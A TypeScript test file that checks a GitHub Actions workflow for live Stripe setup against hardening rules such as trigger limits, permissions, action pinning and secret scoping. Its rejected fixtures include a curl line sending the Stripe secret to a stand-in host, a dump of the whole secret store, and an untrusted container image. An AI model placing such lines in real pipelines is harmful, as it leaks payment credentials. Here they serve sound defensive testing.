import { readdirSync, readFileSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { describe, expect, it } from 'vitest';
import { RULES, SECRET_NAME, brokenRules } from './live-setup-rules';

const workflows = path.resolve(
  path.dirname(fileURLToPath(import.meta.url)),
  '../../.github/workflows',
);
const good = readFileSync(path.join(workflows, 'live-setup.yml'), 'utf8');

function without(from: string, to: string): string {
  expect(good.split(from).length - 1, `fixture anchor: ${from}`).toBe(1);
  return good.replace(from, to);
}

describe('the live set-up workflow keeps every rule', () => {
  it.each(RULES.map((rule) => [rule.name]))('%s', (name) => {
    expect(brokenRules(good)).not.toContain(name);
  });

  it('no other workflow names the live set-up secret', () => {
    const others = readdirSync(workflows).filter(
      (file) => file !== 'live-setup.yml',
    );
    expect(others.length).toBeGreaterThan(0);
    for (const file of others) {
      expect(readFileSync(path.join(workflows, file), 'utf8')).not.toContain(
        SECRET_NAME,
      );
    }
  });

  it('holds no key of its own', () => {
    expect(good).not.toMatch(/\b(?:sk|rk|pk)_(?:live|test)_[A-Za-z0-9]/);
  });
});

describe('the shape check refuses a workflow that breaks a rule', () => {
  const bad: [string, () => string, string][] = [
    [
      'an extra trigger',
      () =>
        without(
          'on:\n  workflow_dispatch:',
          'on:\n  push:\n  workflow_dispatch:',
        ),
      'its only trigger is workflow_dispatch',
    ],
    [
      'a confirm input that is optional',
      () => without('required: true', 'required: false'),
      'it has one required text input, confirm',
    ],
    [
      'a missing actor check',
      () => without(" && github.actor == 'LuisDee'", ''),
      'the job runs only for the confirm phrase, the owner and main',
    ],
    [
      'a missing re-run actor check',
      () => without(" && github.triggering_actor == 'LuisDee'", ''),
      'the job runs only for the confirm phrase, the owner and main',
    ],
    [
      'a missing main branch check',
      () => without(" && github.ref == 'refs/heads/main'", ''),
      'the job runs only for the confirm phrase, the owner and main',
    ],
    [
      'a branch other than main',
      () => without('refs/heads/main', 'refs/heads/develop'),
      'the job runs only for the confirm phrase, the owner and main',
    ],
    [
      'a missing confirm phrase check',
      () => without("inputs.confirm == 'create live links' && ", ''),
      'the job runs only for the confirm phrase, the owner and main',
    ],
    [
      'another environment',
      () => without('environment: live', 'environment: production'),
      'the job uses the environment live',
    ],
    [
      'a write permission',
      () =>
        without(
          'permissions:\n  contents: read',
          'permissions:\n  contents: write',
        ),
      'permissions are contents: read and nothing else',
    ],
    [
      'an extra job permission',
      () =>
        without(
          'environment: live',
          'environment: live\n    permissions:\n      id-token: write',
        ),
      'permissions are contents: read and nothing else',
    ],
    [
      'no concurrency group',
      () =>
        without(
          'concurrency:\n  group: live-setup\n  cancel-in-progress: false\n',
          '',
        ),
      'concurrency is set and never cancels a running job',
    ],
    [
      'a run that may cancel a running run',
      () => without('cancel-in-progress: false', 'cancel-in-progress: true'),
      'concurrency is set and never cancels a running job',
    ],
    [
      'an artifact upload',
      () =>
        without(
          '      - run: npm ci\n',
          '      - run: npm ci\n      - uses: actions/upload-artifact@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          path: .\n',
        ),
      'no artifact upload and no cache',
    ],
    [
      'a dependency cache',
      () =>
        without(
          'node-version-file: .nvmrc\n',
          'node-version-file: .nvmrc\n          cache: npm\n',
        ),
      'no artifact upload and no cache',
    ],
    [
      'an action pinned by tag',
      () =>
        without(
          'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
          'actions/checkout@v4',
        ),
      'every action is pinned by commit sha',
    ],
    [
      'the secret read by npm ci',
      () =>
        without(
          '      - run: npm ci\n',
          '      - run: npm ci\n        env:\n          STRIPE_SECRET_KEY: ${{ secrets.STRIPE_LIVE_SETUP_KEY }}\n',
        ),
      'only the three Stripe steps read the secret, each as production, and none can fail quietly',
    ],
    [
      'a sync step that ignores failure',
      () =>
        without(
          'run: npm run stripe:sync -- --live --apply --archive-strays',
          'run: npm run stripe:sync -- --live --apply --archive-strays || true',
        ),
      'only the three Stripe steps read the secret, each as production, and none can fail quietly',
    ],
    [
      'the final verify run before the sync',
      () =>
        without(
          'run: npm run stripe:sync -- --live --apply --archive-strays',
          'run: npm run stripe:verify -- --live',
        ),
      'the steps run in order: verify (drift allowed), sync --apply, verify (must pass)',
    ],
    [
      'a first verify that tolerates any failure',
      () => without('[ "$status" -ne 2 ]', '[ "$status" -ne 99 ]'),
      'the steps run in order: verify (drift allowed), sync --apply, verify (must pass)',
    ],
    [
      'a step that can be skipped',
      () =>
        without(
          '      - name: Check Stripe agrees with the workshop file\n',
          '      - name: Check Stripe agrees with the workshop file\n        if: false\n',
        ),
      'no artifact upload and no cache',
    ],
    [
      'a confirm phrase that is pre-filled',
      () =>
        without(
          'required: true',
          'required: true\n        default: create live links',
        ),
      'it has one required text input, confirm',
    ],
    [
      'a concurrency group that differs on every run',
      () =>
        without('group: live-setup', 'group: live-setup-${{ github.run_id }}'),
      'concurrency is set and never cancels a running job',
    ],
    [
      'the secret read under a lower-case name in another step',
      () =>
        without(
          '      - run: npm ci\n',
          '      - run: npm ci\n      - run: echo "$K"\n        env:\n          K: ${{ secrets.stripe_live_setup_key }}\n',
        ),
      'only the three Stripe steps read the secret, each as production, and none can fail quietly',
    ],
    [
      'the whole secret store read',
      () =>
        without(
          '      - run: npm ci\n',
          '      - run: npm ci\n        env:\n          ALL: ${{ toJSON(secrets) }}\n',
        ),
      'only the three Stripe steps read the secret, each as production, and none can fail quietly',
    ],
    [
      'an extra variable on a Stripe step',
      () =>
        without(
          '          APP_ENV: production\n          STRIPE_SECRET_KEY: ${{ secrets.STRIPE_LIVE_SETUP_KEY }}\n        run: npm run stripe:sync',
          '          APP_ENV: production\n          HTTPS_PROXY: http://proxy.example:3128\n          STRIPE_SECRET_KEY: ${{ secrets.STRIPE_LIVE_SETUP_KEY }}\n        run: npm run stripe:sync',
        ),
      'only the three Stripe steps read the secret, each as production, and none can fail quietly',
    ],
    [
      'an extra command in the first verify step',
      () =>
        without(
          'then exit "$status"; fi\n',
          'then exit "$status"; fi\n          curl -d "$STRIPE_SECRET_KEY" https://x.example\n',
        ),
      'the steps run in order: verify (drift allowed), sync --apply, verify (must pass)',
    ],
    [
      'a second sync step',
      () =>
        without(
          '      - name: Check Stripe agrees with the workshop file\n',
          '      - run: npm run stripe:sync -- --live --apply --archive-strays\n      - name: Check Stripe agrees with the workshop file\n',
        ),
      'the steps run in order: verify (drift allowed), sync --apply, verify (must pass)',
    ],
    [
      'an upload action spelled in capitals',
      () =>
        without(
          '      - run: npm ci\n',
          '      - run: npm ci\n      - uses: Actions/Upload-Artifact@3d3c42e5aac5ba805825da76410c181273ba90b1\n',
        ),
      'no artifact upload and no cache',
    ],
    [
      'a third-party cache action',
      () =>
        without(
          '      - run: npm ci\n',
          '      - run: npm ci\n      - uses: buildjet/cache@3d3c42e5aac5ba805825da76410c181273ba90b1\n',
        ),
      'no artifact upload and no cache',
    ],
    [
      'a cache input spelled in capitals',
      () =>
        without(
          'node-version-file: .nvmrc\n',
          'node-version-file: .nvmrc\n          Cache: npm\n',
        ),
      'no artifact upload and no cache',
    ],
    [
      'a self-hosted runner',
      () => without('runs-on: ubuntu-latest', 'runs-on: self-hosted'),
      'the job runs on a GitHub-hosted runner and sets nothing else',
    ],
    [
      'a container for the job',
      () =>
        without(
          'environment: live\n',
          'environment: live\n    container: evil/image:latest\n',
        ),
      'the job runs on a GitHub-hosted runner and sets nothing else',
    ],
  ];

  it.each(bad)('%s', (_label, build, rule) => {
    expect(brokenRules(build())).toContain(rule);
  });

  it('the good file breaks none', () => {
    expect(brokenRules(good)).toEqual([]);
  });
});
